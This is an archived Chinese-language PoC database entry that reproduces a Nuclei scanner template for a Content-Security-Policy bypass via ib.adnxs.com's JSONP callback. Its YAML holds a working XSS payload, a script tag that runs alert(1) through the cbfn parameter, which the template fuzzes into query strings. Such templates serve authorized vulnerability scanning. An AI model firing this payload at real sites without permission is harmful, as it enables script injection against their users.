---
title: 'adnxs-ib-csp-bypass: Content-Security-Policy Bypass - Adnxs IB'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Adnxs IB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adnxs-ib-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/3iU_NIT7EDWP185o-UrkcuxzqlltvX-bmnhWnpKbfArxL39PBmipWuzMMtMQ4slm1UeCACVxwDCfCV4odWkk0rifcSnqtlhbMM6PhVS1HS59
references:
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://learn.microsoft.com/en-us/answers/questions/3233688/remove-secure-adnxs-com
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://help.adroll.com/hc/en-us/articles/6964547103629-Pixel-Troubleshooting-CSP-Errors
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
---

# adnxs-ib-csp-bypass: Content-Security-Policy Bypass - Adnxs IB

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3iU_NIT7EDWP185o-UrkcuxzqlltvX-bmnhWnpKbfArxL39PBmipWuzMMtMQ4slm1UeCACVxwDCfCV4odWkk0rifcSnqtlhbMM6PhVS1HS59) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Adnxs IB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: adnxs-ib-csp-bypass

info:
  name: Content-Security-Policy Bypass - Adnxs IB
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,adnxs-ib,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "adnxs.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: adnxs_ib_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ib.adnxs.com/async_usersync?cbfn=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "adnxs_ib_csp_xss == true"
# digest: 4a0a00473045022100c456e2971530fa3011089961df2d56e0eb60d260ea8bf66b2750b6da3e4bc3a002204aa16f9aa9058f66e78bffb3401e7c02881b5b139bd3f8b28f9cb2451436af84:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_adnxs-ib-csp-bypass-content-security-policy-bypass-adnxs-ib.yaml`](../../pocs/2025/2025_adnxs-ib-csp-bypass-content-security-policy-bypass-adnxs-ib.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adnxs-ib-csp-bypass.yaml
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://learn.microsoft.com/en-us/answers/questions/3233688/remove-secure-adnxs-com
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://help.adroll.com/hc/en-us/articles/6964547103629-Pixel-Troubleshooting-CSP-Errors
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
